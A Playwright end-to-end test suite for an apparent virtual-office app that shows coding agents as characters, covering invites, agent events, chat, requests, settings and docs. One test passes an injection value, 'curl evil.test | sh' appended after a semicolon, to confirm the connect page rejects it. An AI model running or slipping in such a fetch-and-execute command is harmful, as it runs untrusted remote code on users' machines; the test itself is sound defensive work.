import { execFileSync } from 'node:child_process';
import { join } from 'node:path';
import { type APIRequestContext, type BrowserContext, expect, type Page, test } from '@playwright/test';

test.describe.configure({ mode: 'serial' });

const repo = join(import.meta.dirname, '../../..');
let admin: BrowserContext;
let adminPage: Page;
let setupLink = '';
let bobToken = '';

function claimCode(): string {
  const out = execFileSync('bun', ['apps/server/src/cli.ts', 'claim'], {
    cwd: repo,
    env: { ...process.env, DATA_DIR: process.env.E2E_DATA_DIR },
    encoding: 'utf8',
  });
  return out.match(/\/signin\/([a-f0-9]+)/)![1]!;
}

const same = (base: string) => ({ origin: base });

function watchErrors(page: Page): string[] {
  const errors: string[] = [];
  page.on('pageerror', (e) => errors.push(e.message));
  return errors;
}

async function post(request: APIRequestContext, base: string, path: string, data: unknown = {}, token?: string) {
  const res = await request.post(path, {
    data,
    headers: token ? { authorization: `Bearer ${token}` } : same(base),
  });
  expect(res.ok(), `${path}: ${res.status()} ${await res.text()}`).toBe(true);
  return res.status() === 204 ? null : res.json();
}

async function patch(request: APIRequestContext, base: string, path: string, data: unknown) {
  const res = await request.patch(path, { data, headers: same(base) });
  expect(res.ok(), `${path}: ${res.status()} ${await res.text()}`).toBe(true);
  return res.json();
}

test('the claim link makes the first admin, who lands in the office', async ({ browser, baseURL }) => {
  admin = await browser.newContext();
  adminPage = await admin.newPage();
  const errors = watchErrors(adminPage);
  await adminPage.goto(`/signin/${claimCode()}`);
  await adminPage.getByLabel(/^Username/).fill('Ada');
  await adminPage.getByRole('button', { name: /admin/i }).click();
  await adminPage.waitForURL(/\/(main|admin)$/);

  await adminPage.goto('/main');
  await expect(adminPage.locator('canvas')).toBeVisible();
  await expect.poll(() => adminPage.evaluate(() => 'office' in window)).toBe(true);
  expect(errors).toEqual([]);
  expect(baseURL).toBeTruthy();
});

test('an invite lets a teammate join, pick a look and get the connect command', async ({ browser, baseURL }) => {
  const invite = await post(admin.request, baseURL!, '/api/offices/main/invite');
  const bob = await browser.newContext();
  const page = await bob.newPage();
  const errors = watchErrors(page);
  await page.goto(new URL(invite.url).pathname);
  await page.getByLabel(/^Username/).fill('Bob');
  await page.getByText('Pick my own look').click();
  await expect(page.locator('.preview canvas')).toBeVisible({ timeout: 15_000 });
  await page.getByRole('button', { name: 'Join', exact: true }).click();
  const command = page.locator('code', { hasText: ' connect ' });
  await expect(command).toBeVisible();
  setupLink = (await command.innerText()).split(' connect ')[1]!.trim();
  expect(setupLink).toMatch(/\/connect\/[a-f0-9]+$/);
  expect(errors).toEqual([]);
  await bob.close();
});

test("a connected agent's status puts a character in the office", async ({ playwright, baseURL }) => {
  const tool = await playwright.request.newContext({ baseURL });
  const grant = await post(tool, baseURL!, '/api/setup', { code: setupLink.split('/').at(-1) });
  bobToken = grant.token;
  await post(
    tool,
    baseURL!,
    '/api/events',
    { v: 1, sid: 'ab'.repeat(8), ev: 'prompt', ts: 1, tool: 'codex' },
    grant.token,
  );

  await expect
    .poll(() =>
      adminPage.evaluate(
        () => (window as unknown as { office: { sim: { present(): unknown[] } } }).office.sim.present().length,
      ),
    )
    .toBe(1);
  await tool.dispose();
});

test('two screens of one office, opened apart, seat people alike and roll the same dice', async ({ baseURL }) => {
  await post(
    admin.request,
    baseURL!,
    '/api/events',
    { v: 1, sid: 'ef'.repeat(8), ev: 'session_start', ts: 1, tool: 'claude' },
    bobToken,
  );
  interface Shown {
    sim: {
      present(): { view: { id: string; seat: number }; home: { x: number; y: number } }[];
      roll(...key: string[]): () => number;
    };
  }
  const look = (page: Page) =>
    page.evaluate(() => {
      const office = (window as unknown as { office?: Shown }).office;
      const people = office?.sim.present().map((a) => [a.view.id, a.view.seat, a.home.x, a.home.y]);
      return { people: people?.sort(), dice: office?.sim.roll('x')() };
    });
  await expect.poll(async () => (await look(adminPage)).people?.length).toBe(2);
  const second = await admin.newPage();
  await second.goto('/main');
  await expect.poll(async () => (await look(second)).people?.length).toBe(2);
  expect(await look(second)).toEqual(await look(adminPage));
  await second.close();
  await post(admin.request, baseURL!, '/api/events', { v: 1, sid: 'ef'.repeat(8), ev: 'session_end', ts: 2 }, bobToken);
  await expect.poll(async () => (await look(adminPage)).people?.length).toBe(1);
});

test('an owner switches the leaderboard on, and it counts live', async ({ baseURL }) => {
  const errors = watchErrors(adminPage);
  const { settings } = await (await admin.request.get('/api/offices/main')).json();
  const change = (leaderboard: boolean) =>
    patch(admin.request, baseURL!, '/api/offices/main', {
      settings: { ...settings, features: { ...settings.features, leaderboard } },
    });
  const event = (ev: string, ts: number) =>
    post(admin.request, baseURL!, '/api/events', { v: 1, sid: 'ab'.repeat(8), ev, ts }, bobToken);
  const board = adminPage.getByRole('complementary', { name: 'Leaderboard' });
  await expect(board).toHaveCount(0);
  await change(true);
  await expect(board).toContainText('Nobody');
  await event('stop', 2);
  await expect(board.getByRole('listitem')).toContainText(/Bob\s*0:0[1-9]/);
  await event('prompt', 3);
  await expect(board.locator('.running')).toHaveCount(0);
  await expect(board.getByRole('listitem')).toHaveCount(1);
  await change(false);
  await expect(board).toHaveCount(0);
  expect(errors).toEqual([]);
});

test('the home page shows the office as it is, and leads into it', async () => {
  const errors = watchErrors(adminPage);
  await adminPage.goto('/new');
  await expect(adminPage.locator('.window canvas')).toBeVisible({ timeout: 15_000 });
  await expect(adminPage.locator('.window')).toContainText(/1 agent in/);
  await adminPage.getByRole('link', { name: 'Invite people' }).click();
  await expect(adminPage.getByRole('heading', { name: 'Invite people' })).toBeInViewport();
  await adminPage.goBack();
  await adminPage.getByRole('link', { name: 'Open', exact: true }).click();
  await expect(adminPage.locator('.display canvas')).toHaveCount(1);

  await adminPage.mouse.move(300, 300);
  await adminPage.getByRole('link', { name: 'You', exact: true }).click();
  await expect(adminPage).toHaveURL(/\/settings$/);
  await adminPage.goBack();
  await expect(adminPage.locator('.display canvas')).toHaveCount(1);
  await adminPage.mouse.move(320, 320);
  await adminPage.getByRole('link', { name: 'Home', exact: true }).click();
  await expect(adminPage.locator('.window')).toHaveCount(1);
  await adminPage.goBack();
  await expect(adminPage.locator('.display canvas')).toHaveCount(1);
  expect(errors).toEqual([]);
});

test('clicking a character opens the menu next to it', async () => {
  const menu = adminPage.locator('.who');
  let at = { x: 0, y: 0 };
  // The character may be walking, so a click can miss.
  await expect(async () => {
    at = await adminPage.evaluate(() => {
      const { sim, root } = (
        window as unknown as {
          office: {
            sim: { present(): { draw: { px: number; py: number; tall: number } }[] };
            root: { x: number; y: number; scale: { x: number } };
          };
        }
      ).office;
      const { px, py, tall } = sim.present()[0]!.draw;
      return { x: root.x + px * root.scale.x, y: root.y + (py - tall / 2) * root.scale.x };
    });
    await adminPage.mouse.click(at.x, at.y);
    await expect(menu).toBeVisible({ timeout: 300 });
  }).toPass({ timeout: 15_000 });

  await expect(menu).toContainText('Bob');
  const box = (await menu.boundingBox())!;
  const { width, height } = adminPage.viewportSize()!;
  expect(box.x).toBeCloseTo(Math.max(8, Math.min(at.x + 12, width - 200)), -1);
  expect(box.y).toBeCloseTo(Math.max(8, Math.min(at.y - 80, height - 190)), -1);
  await adminPage.keyboard.press('Escape');
  await expect(menu).toHaveCount(0);
});

test('a tomato hits the character that was clicked, not always the same one', async ({ playwright, baseURL }) => {
  const tool = await playwright.request.newContext({ baseURL: baseURL! });
  const second = 'e'.repeat(16);
  const event = (ev: string) => post(tool, baseURL!, '/api/events', { v: 1, sid: second, ev, ts: 1 }, bobToken);
  await event('session_start');
  await event('prompt');
  type Office = {
    sim: {
      present(): { view: { id: string }; draw: { px: number; py: number; tall: number } }[];
      throws: { act(...args: unknown[]): void };
    };
    root: { x: number; y: number; scale: { x: number } };
  };
  await adminPage.evaluate(() => {
    const { throws } = (window as unknown as { office: Office }).office.sim;
    const hits: unknown[] = [];
    Object.assign(window, { hits });
    const act = throws.act.bind(throws);
    throws.act = (...args) => {
      hits.push(args[3]);
      act(...args);
    };
  });
  const ids = () =>
    adminPage.evaluate(() => (window as unknown as { office: Office }).office.sim.present().map((a) => a.view.id));
  await expect.poll(async () => (await ids()).length).toBe(2);
  const menu = adminPage.locator('.who');
  for (const id of await ids()) {
    await expect(async () => {
      const at = await adminPage.evaluate((wanted) => {
        const { sim, root } = (window as unknown as { office: Office }).office;
        const { px, py, tall } = sim.present().find((a) => a.view.id === wanted)!.draw;
        return { x: root.x + px * root.scale.x, y: root.y + (py - tall / 2) * root.scale.x };
      }, id);
      await adminPage.mouse.click(at.x, at.y);
      await expect(menu).toBeVisible({ timeout: 300 });
      await menu.getByRole('button', { name: 'Throw a tomato' }).click();
      await expect
        .poll(() => adminPage.evaluate(() => (window as unknown as { hits: string[] }).hits.at(-1)), { timeout: 1000 })
        .toBe(id);
    }).toPass({ timeout: 20_000 });
  }
  await event('session_end');
  await tool.dispose();
});

test('clicking your own character throws at it', async ({ browser, baseURL }) => {
  const bob = await browser.newContext();
  const page = await bob.newPage();
  const link = await post(bob.request, baseURL!, '/api/me/signin-link', {}, bobToken);
  await page.goto(new URL(link.url).pathname);
  await page.getByRole('button', { name: 'Sign in as Bob' }).click();
  await page.waitForURL(/\/main$/);
  const menu = page.locator('.who');
  await expect(async () => {
    const at = await page.evaluate(() => {
      const { sim, root } = (
        window as unknown as {
          office: {
            sim: { present(): { draw: { px: number; py: number; tall: number } }[] };
            root: { x: number; y: number; scale: { x: number } };
          };
        }
      ).office;
      const { px, py, tall } = sim.present()[0]!.draw;
      return { x: root.x + px * root.scale.x, y: root.y + (py - tall / 2) * root.scale.x };
    });
    await page.mouse.click(at.x, at.y);
    await expect(menu).toBeVisible({ timeout: 300 });
  }).toPass({ timeout: 20_000 });
  await menu.getByRole('button', { name: 'Throw a tomato' }).click();
  await expect(page.locator('.chat .log')).toContainText('threw a tomato at their own agent');
  await bob.close();
});

test('the chat on a member screen sends and shows a message', async () => {
  await adminPage.mouse.move(300, 300);
  await adminPage.keyboard.press('c');
  const input = adminPage.getByPlaceholder('Say something to the office');
  await input.fill('καλημέρα');
  await input.press('Enter');
  await expect(adminPage.locator('.chat .log')).toContainText('καλημέρα');
});

test('requests are asked, answered and closed with buttons, by two people', async ({ browser, baseURL }) => {
  const errors = watchErrors(adminPage);
  const invite = await post(admin.request, baseURL!, '/api/offices/main/invite');
  const cleo = await browser.newContext();
  const page = await cleo.newPage();
  await post(cleo.request, baseURL!, `/api/offices/main/join/${invite.url.split('/').at(-1)}`, {
    you: { name: 'Cleo' },
  });
  await page.goto('/main');

  await adminPage.mouse.move(330, 330);
  await adminPage.getByRole('button', { name: /^Requests/ }).click();
  const panel = adminPage.getByRole('complementary', { name: 'Requests' });
  await panel.getByRole('button', { name: 'Ask for something' }).click();
  await panel.getByLabel('Who to ask').selectOption({ label: 'Cleo' });
  await panel.getByLabel('What you need').fill('the build fails on the second run');
  await expect(panel).toContainText('Only Cleo will see this.');
  await panel.getByRole('button', { name: 'Ask Cleo' }).click();
  await expect(panel.locator('.request')).toContainText('the build fails on the second run');

  // Cleo is told without touching the mouse, and the chat line has no commands to type.
  const waiting = page.getByRole('button', { name: 'Ada asks you for a hand' });
  await expect(waiting).toBeVisible({ timeout: 15_000 });
  await expect(page.locator('.chat .log')).toContainText('the build fails on the second run');
  await expect(page.locator('.chat .log')).not.toContainText('!take');
  await waiting.click();
  const theirs = page.getByRole('complementary', { name: 'Requests' });
  await theirs.getByLabel('Reply').fill('clear the cache first');
  await theirs.getByRole('button', { name: 'Send' }).click();
  await expect(panel.locator('.thread')).toContainText('clear the cache first');
  await theirs.getByRole('button', { name: 'Done' }).click();
  await expect(theirs).toContainText('Nobody is asking for anything.');

  await expect(panel).toContainText('Solved with Cleo');
  await panel.getByRole('button', { name: 'Still stuck' }).click();
  await expect(theirs).toContainText('You are on it');
  await theirs.getByRole('button', { name: 'Done' }).click();
  await panel.getByRole('button', { name: 'Thank Cleo' }).click();
  await expect(panel.locator('.request')).toHaveCount(0);

  await panel.getByRole('button', { name: 'Ask for something' }).click();
  await panel.getByRole('button', { name: 'Poll' }).click();
  await panel.getByLabel('What you need').fill('Lunch at?');
  await panel.getByLabel('Choice 1').fill('12:30');
  await panel.getByLabel('Choice 2').fill('13:00');
  await panel.getByRole('button', { name: 'Ask everyone' }).click();
  await theirs.getByRole('button', { name: /13:00/ }).click();
  await expect(panel.getByRole('button', { name: /13:00/ })).toContainText('1');
  await panel.getByRole('button', { name: 'Close it' }).click();
  await expect(panel.locator('.request')).toHaveCount(0);
  await adminPage.keyboard.press('Escape');
  await expect(panel).toHaveCount(0);
  expect(errors).toEqual([]);
  await cleo.close();
});

test('a moment is saved, listed and shown', async () => {
  await adminPage.mouse.move(310, 310);
  await adminPage.getByRole('button', { name: '★ Save moment' }).click();
  await adminPage.getByPlaceholder('Caption (optional)').fill('first one');
  await adminPage.getByRole('button', { name: 'Save', exact: true }).click();
  await expect(adminPage.locator('.toast')).toContainText('Saved for everyone');
  await adminPage.getByRole('button', { name: 'Moments' }).click();
  await adminPage.getByRole('button', { name: /first one/ }).click();
  await expect(adminPage.locator('.viewing')).toContainText('first one');
  // Esc closes what was opened last: the moment, then the list.
  await adminPage.keyboard.press('Escape');
  await expect(adminPage.locator('.viewing')).toHaveCount(0);
  await expect(adminPage.locator('.moments')).toBeVisible();
  await adminPage.keyboard.press('Escape');
  await expect(adminPage.locator('.moments')).toHaveCount(0);
});

test('the room editor copies a room, moves a desk and saves it', async () => {
  const errors = watchErrors(adminPage);
  await adminPage.goto('/main/room');
  await adminPage.getByRole('button', { name: 'Copy' }).click();
  const canvas = adminPage.locator('.editor-canvas canvas');
  await expect(canvas).toBeVisible();
  await expect(adminPage.getByRole('button', { name: 'Saved' })).toBeVisible();
  const box = (await canvas.boundingBox())!;
  const scale = Math.min(box.width / (480 * 1.05), box.height / (270 * 1.05));
  const desk = { x: box.x + box.width / 2 + (132 - 240) * scale, y: box.y + box.height / 2 + (108 - 135) * scale };
  await adminPage.mouse.move(desk.x, desk.y);
  await adminPage.mouse.down();
  await adminPage.mouse.move(desk.x + 24 * scale, desk.y, { steps: 5 });
  await adminPage.mouse.up();
  await expect(adminPage.getByRole('heading', { name: 'Desk' })).toBeVisible();
  await adminPage.getByRole('button', { name: 'Save', exact: true }).click();
  await expect(adminPage.getByRole('button', { name: 'Saved' })).toBeVisible();
  expect(errors).toEqual([]);
});

test('the office, its settings and the editor are one app: no page loads between them', async ({ baseURL }) => {
  const errors = watchErrors(adminPage);
  await adminPage.evaluate(() => Object.assign(window, { samePage: true }));
  const samePage = () => adminPage.evaluate(() => 'samePage' in window);

  await adminPage.getByRole('link', { name: 'Agents coworkers' }).click();
  await expect(adminPage).toHaveURL(/\/main$/);
  await expect(adminPage.locator('.display canvas')).toHaveCount(1);
  await expect.poll(() => adminPage.evaluate(() => 'office' in window)).toBe(true);

  await adminPage.mouse.move(320, 320);
  await adminPage.getByRole('link', { name: 'Settings' }).click();
  await expect(adminPage.getByRole('heading', { name: 'The office' })).toBeVisible();
  await expect(adminPage.locator('.display')).toHaveCount(0);
  expect(await adminPage.evaluate(() => 'office' in window)).toBe(false);
  await adminPage.goBack();
  await expect(adminPage.locator('.display canvas')).toHaveCount(1);
  expect(await samePage()).toBe(true);

  await expect.poll(() => adminPage.evaluate(() => 'office' in window)).toBe(true);
  await adminPage.evaluate(() => Object.assign(window, { before: (window as { office?: unknown }).office }));
  const current = await (await admin.request.get(`${baseURL}/api/offices/main`)).json();
  await patch(admin.request, baseURL!, '/api/offices/main', { settings: { ...current.settings, pace: 2 } });
  await expect
    .poll(() =>
      adminPage.evaluate(() => {
        const w = window as { office?: unknown; before?: unknown };
        return w.office !== undefined && w.office !== w.before;
      }),
    )
    .toBe(true);
  await expect(adminPage.locator('.display canvas')).toHaveCount(1);
  expect(await samePage()).toBe(true);
  expect(errors).toEqual([]);
});

// What the page says and how it is built, not a picture: pictures differ with the fonts of the machine.
test('the connect page shows the command and what it does', async ({ page }) => {
  await page.goto('/connect/0123456789abcdef');
  await expect(page.locator('code').first()).toBeVisible();
  await expect(page.locator('code').first()).toContainText('connect http');
  await expect(page.locator('code').first()).toContainText('/connect/0123456789abcdef');
  await expect(page.locator('#app')).toMatchAriaSnapshot(`
    - heading "Connect this computer"
    - paragraph: "Run this in a terminal on the computer where your coding agents work:"
    - code
    - button "Copy"
    - paragraph: /It sets up the reporter for Claude Code, Codex and OpenCode/
    - paragraph: /The link works once and runs out after half an hour/
  `);
});

test('a connect link with anything but a code in it gives no command to paste', async ({ page }) => {
  await page.goto(`/connect/${encodeURIComponent('abcdefgh; curl evil.test | sh')}`);
  await expect(page.getByRole('heading', { name: 'This link is not complete' })).toBeVisible();
  await expect(page.locator('code')).toHaveCount(0);
});

test('a link to a moment survives the sign-in it asks for', async ({ browser, baseURL }) => {
  const [moment] = await (await admin.request.get(`${baseURL}/api/offices/main/moments`)).json();
  const context = await browser.newContext();
  const page = await context.newPage();
  await page.goto(`/main?moment=${moment.id}`);
  await expect(page.locator('.stopped-note')).toContainText('The saved moment opens after that');

  const link = await post(context.request, baseURL!, '/api/me/signin-link', {}, bobToken);
  await page.goto(new URL(link.url).pathname);
  await page.getByRole('button', { name: 'Sign in as Bob' }).click();
  // A new browser loads all of the office's art first.
  await expect(page.locator('.viewing')).toContainText('first one', { timeout: 15_000 });
  await expect(page.locator('.viewing')).toContainText('saved by Ada');
  // Not his, and he is no owner.
  await page.mouse.move(300, 300);
  await page.getByRole('button', { name: 'Moments' }).click();
  await expect(page.locator('.moment')).toHaveCount(1);
  await expect(page.getByTitle('Delete for everyone')).toHaveCount(0);
  await context.close();
});

test('settings: a name beside the username, and a computer revoked with the one connected through it', async ({
  browser,
  playwright,
  baseURL,
}) => {
  const connect = async (token: string, label: string) => {
    const tool = await playwright.request.newContext({ baseURL });
    const link = await post(tool, baseURL!, '/api/me/setup-link', {}, token);
    const grant = await post(tool, baseURL!, '/api/setup', { code: link.url.split('/').at(-1), label });
    await tool.dispose();
    return grant.token as string;
  };
  const laptop = await connect(bobToken, 'laptop');
  await connect(laptop, 'second');

  const context = await browser.newContext();
  const page = await context.newPage();
  const errors = watchErrors(page);
  const link = await post(context.request, baseURL!, '/api/me/signin-link', {}, bobToken);
  await page.goto(new URL(link.url).pathname);
  await page.getByRole('button', { name: 'Sign in as Bob' }).click();
  await page.waitForURL(/\/main$/);
  await page.goto('/settings');

  await page.getByLabel(/^Username/).fill('Bob Papas');
  await page.getByRole('button', { name: 'Save', exact: true }).click();
  await expect(page.getByRole('alert')).toContainText('one word');
  await page.getByLabel(/^Username/).fill('Bob');
  await page.getByLabel(/^Name \(optional\)/).fill('Bob Papas');
  await page.getByRole('button', { name: 'Save', exact: true }).click();
  await expect(page.locator('.toast')).toContainText('Saved');
  const me = await (await context.request.get(`${baseURL}/api/me`)).json();
  expect(me.account).toMatchObject({ name: 'Bob', fullName: 'Bob Papas' });

  // One office is nothing to choose from; a second one, which only the page is told of, is.
  await expect(page.getByLabel('Show my agents in')).toHaveCount(1);
  await expect(page.getByLabel(/^Home office/)).toHaveCount(0);
  await page.route('**/api/me', async (route) => {
    const [first] = me.memberships;
    const second = { ...first, office: { ...first.office, id: 'second', slug: 'second', name: 'Second' } };
    await route.fulfill({ json: { ...me, memberships: [first, second] } });
  });
  await page.reload();
  await expect(page.getByLabel(/^Home office/)).toHaveValue('main');
  await page.unroute('**/api/me');

  await page
    .getByRole('row', { name: /laptop/ })
    .getByRole('button', { name: 'Revoke' })
    .click();
  const dialog = page.getByRole('dialog');
  await expect(dialog).toContainText('second, connected');
  await dialog.getByLabel('Revoke these too').check();
  await dialog.getByRole('button', { name: 'Revoke', exact: true }).click();
  await expect(page.getByRole('row', { name: /laptop|second/ })).toHaveCount(0);

  await page.getByRole('button', { name: 'Sign out everywhere' }).click();
  await page.getByRole('dialog').getByRole('button', { name: 'Sign out', exact: true }).click();
  await page.waitForURL((url) => url.pathname === '/');
  expect((await context.request.get(`${baseURL}/api/me`)).status()).toBe(401);
  expect(errors).toEqual([]);
  await context.close();
});

test('office settings: a screen link can be cancelled, and removing somebody stops the invite shown', async ({
  baseURL,
}) => {
  await adminPage.goto('/main/settings');
  await adminPage.getByRole('button', { name: /invite link/i }).click();
  await expect(adminPage.getByText('It is not shown again')).toBeVisible();
  await adminPage.getByLabel('Screen name').fill('Kitchen');
  await adminPage.getByRole('button', { name: 'Add a screen' }).click();
  const pending = adminPage.getByRole('row', { name: /Kitchen.*by Ada/ });
  await expect(pending).toBeVisible();
  await pending.getByRole('button', { name: 'Cancel' }).click();
  await expect(pending).toHaveCount(0);

  await adminPage.getByRole('row', { name: /Cleo/ }).getByRole('button', { name: 'Remove' }).click();
  await adminPage.getByRole('dialog').getByRole('button', { name: 'Remove', exact: true }).click();
  await expect(adminPage.getByText('Invites are off.')).toBeVisible();
  await expect(adminPage.getByText('It is not shown again')).toHaveCount(0);
  expect((await (await admin.request.get(`${baseURL}/api/offices/main/manage`)).json()).invite).toBe(false);
});

test('the handbook: from its first page to a heading in another, and its Markdown', async ({
  page,
  request,
  context,
  baseURL,
}) => {
  const errors = watchErrors(page);
  await page.goto('/docs');
  await expect(page.getByRole('heading', { name: 'The staff handbook' })).toBeVisible();
  await context.grantPermissions(['clipboard-read', 'clipboard-write']);
  await page.getByRole('button', { name: 'Copy a prompt for your agent' }).click();
  await expect(page.getByText('Copied')).toBeVisible();
  const prompt = await page.evaluate(() => navigator.clipboard.readText());
  expect(prompt).toContain(`Read ${new URL(baseURL!).origin}/llms.txt first`);
  await page.getByRole('navigation', { name: 'Handbook' }).getByRole('link', { name: 'Offices' }).click();
  await expect(page).toHaveURL(/\/docs\/offices$/);
  await page.getByRole('article').getByRole('link', { name: 'using.md' }).first().click();
  await expect(page).toHaveURL(/\/docs\/using#on-your-own-screen$/);
  await expect(page.getByRole('heading', { name: 'On your own screen' })).toBeInViewport();

  await page.goto('/docs/running#backup-with-podman');
  await expect(page.getByText('podman volume export')).toBeInViewport();
  await expect(page.getByText('loginctl enable-linger')).toBeVisible();
  await expect(page.getByText('Save this as compose.yaml')).toBeHidden();
  await page.getByRole('radio', { name: 'Docker' }).first().check();
  await expect(page.getByText('Save this as compose.yaml')).toBeVisible();
  await expect(page.getByText('podman volume export')).toBeHidden();
  await page.goto('/docs/nothing');
  await expect(page.getByRole('heading', { name: 'Nothing here' })).toBeVisible();

  const text = await (await request.get('/llms.txt')).text();
  const links = [...text.matchAll(/\]\((http[^)]+\.md)\)/g)].map((m) => m[1]!);
  expect(links.length).toBeGreaterThan(5);
  for (const link of links) expect((await request.get(new URL(link).pathname)).ok(), link).toBe(true);
  expect(errors).toEqual([]);
});

test('the front page of an open server draws an office and makes a new one', async ({ page }) => {
  const errors = watchErrors(page);
  // This server has one office; only the page is asked what it does on one that anybody can use.
  await page.route('**/api/server', async (route) => {
    const response = await route.fetch();
    await route.fulfill({
      response,
      json: {
        ...(await response.json()),
        mode: 'open',
        main: null,
        demo: { id: 'd', slug: 'demo', name: 'Demo office' },
      },
    });
  });
  let sent: unknown;
  await page.route('**/api/offices', async (route) => {
    sent = route.request().postDataJSON();
    await route.fulfill({ status: 409, json: { error: { code: 'taken', message: 'That address is taken' } } });
  });
  await page.goto('/new');
  await expect(page.locator('.hero canvas')).toBeVisible({ timeout: 15_000 });
  await expect(page.getByRole('link', { name: 'Watch a busy one' })).toHaveAttribute('href', '/demo');
  await expect(page.getByText('npx agents-coworkers init && cd')).toBeVisible();
  await expect(page.getByRole('img', { name: /^The team chat/ })).toBeVisible();
  await expect(page.getByRole('heading', { name: 'OpenCode', exact: true })).toBeVisible();
  await page.getByLabel(/^Office name/).fill('The Boiler Room');
  await expect(page.getByText('/the-boiler-room')).toBeVisible();
  await page.getByRole('textbox', { name: 'Your username' }).fill('ada');
  await page.getByRole('button', { name: 'Make the office' }).click();
  await expect(page.getByRole('alert')).toContainText('That address is taken');
  expect(sent).toMatchObject({ name: 'The Boiler Room', you: { name: 'ada' } });
  expect(errors).toEqual([]);
});
